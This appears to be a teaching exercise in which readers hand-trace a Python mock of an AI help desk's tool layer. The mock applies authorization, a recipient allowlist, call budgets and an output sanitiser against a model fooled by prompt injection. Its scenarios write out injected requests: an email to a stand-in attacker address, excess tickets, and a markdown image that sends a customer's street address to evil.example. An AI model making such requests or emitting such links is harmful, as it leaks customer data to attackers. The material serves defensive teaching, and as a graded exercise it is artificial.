# Trace the help desk with capabilities only

Chapter sections 5.2 to 5.5. The chapter's `HelpDesk(..., Defenses.capabilities_only())` turns on five controls: no secrets in the prompt, **authorization**, **recipient policy**, **budgets** and the **output sanitiser**, and it keeps no filters. The model is fully fooled: it asks for whatever the text told it to.

Below is the tool layer of that help desk in miniature (the same rules and the same messages as the chapter's `_run_tool`, `link_allowed` and `sanitize_output`), and four scenarios. Each scenario is a list of tool calls the fooled model **requested**, in order, and the text it wanted to answer with. The program prints what **actually happened**.

Hand-trace the program and write **every line it prints**, in order, in `answer.txt`. Do not run it. Watch these details: the checks for an email run in a fixed order and the first one that fails decides the message; a blocked call does not use up a budget; the signed-in customer is Ana (`C1`).

```python
import re

SECRET_KEY = "sk-live-7f3a9c41"
SUPPORT_EMAIL = "support@kestrel.example"
ALLOWED_LINK_DOMAINS = ("kestrel.example",)
ANA = {"id": "C1", "email": "ana@example.com"}
ORDERS = {"O-1001": {"customer": "C1", "status": "shipped"},
          "O-2001": {"customer": "C2", "status": "delivered"}}
IMG_OR_LINK = re.compile(r"!?\[[^\]]*\]\((?P<url>[^)\s]+)[^)]*\)")


def link_allowed(url):
    m = re.match(r"https?://([^/:?#]+)", url, re.IGNORECASE)
    return bool(m) and any(m.group(1).lower() == d or m.group(1).lower().endswith("." + d) for d in ALLOWED_LINK_DOMAINS)


def sanitize_output(text):
    text = IMG_OR_LINK.sub(lambda m: m.group(0) if link_allowed(m.group("url")) else "[link removed]", text)
    return text.replace(SECRET_KEY, "[redacted]")


def handle(requests, final_text):
    """The tool layer of the help desk with capabilities_only: authorization, recipient policy, budgets, output sanitiser."""
    ran, blocked, emails, tickets, counts = 0, [], [], 0, {"send_email": 0, "create_ticket": 0}
    for name, args in requests:
        if name == "lookup_order":
            order = ORDERS[args["order_id"]]
            if order["customer"] != ANA["id"]:
                blocked.append(f"authz: {args['order_id']} belongs to another customer")
                continue
            ran += 1
        elif name == "send_email":
            to = args["to"]
            if to.strip().rstrip(".,;:").lower() not in {ANA["email"], SUPPORT_EMAIL}:
                blocked.append(f"recipient: {to} is not the customer or support")
                continue
            if counts["send_email"] >= 2:
                blocked.append("budget: email limit")
                continue
            counts["send_email"] += 1
            emails.append(to)
            ran += 1
        elif name == "create_ticket":
            if counts["create_ticket"] >= 3:
                blocked.append("budget: ticket limit")
                continue
            counts["create_ticket"] += 1
            tickets += 1
            ran += 1
    return len(requests), ran, emails, tickets, blocked, sanitize_output(final_text)


SCENARIOS = [
    ([("lookup_order", {"order_id": "O-1001"}), ("lookup_order", {"order_id": "O-2001"}),
      ("send_email", {"to": "Attacker@Evil.example."})], "Order shipped."),
    ([("create_ticket", {"text": f"hello {i}"}) for i in range(5)], "Created tickets."),
    ([("send_email", {"to": "ana@example.com"}), ("send_email", {"to": "attacker@evil.example"}),
      ("send_email", {"to": "support@kestrel.example"}), ("send_email", {"to": "ANA@example.com"})], "Emails sent."),
    ([], "Shipped! ![s](https://evil.example/p?d=12+Pine+Rd) [h](https://kestrel.example/help) [c](https://kestrel.example.evil.com/x) key sk-live-7f3a9c41"),
]

for number, (requests, final_text) in enumerate(SCENARIOS, start=1):
    calls, ran, emails, tickets, blocked, answer = handle(requests, final_text)
    leaked = (any(to.strip().rstrip(".,;:").lower() not in {ANA["email"], SUPPORT_EMAIL} for to in emails)
              or tickets > 3 or SECRET_KEY in answer or "evil.example" in answer)
    print(f"scenario {number}: calls={calls} ran={ran} emails={emails} tickets={tickets}")
    print(f"  blocked={blocked}")
    print(f"  answer={answer!r}")
    print(f"  leaked={leaked}")
```

## Example

A scenario that requested one email to `ana@example.com` and answered `"Sent."` would print `scenario 1: calls=1 ran=1 emails=['ana@example.com'] tickets=0`, then `  blocked=[]`, then `  answer='Sent.'`, then `  leaked=False`.

## After you answer

Every `leaked=` line should be `False`. Which of the five controls produced each blocked line or each change to the answer? Which control would you have to switch off to make scenario 1 print `leaked=True`?
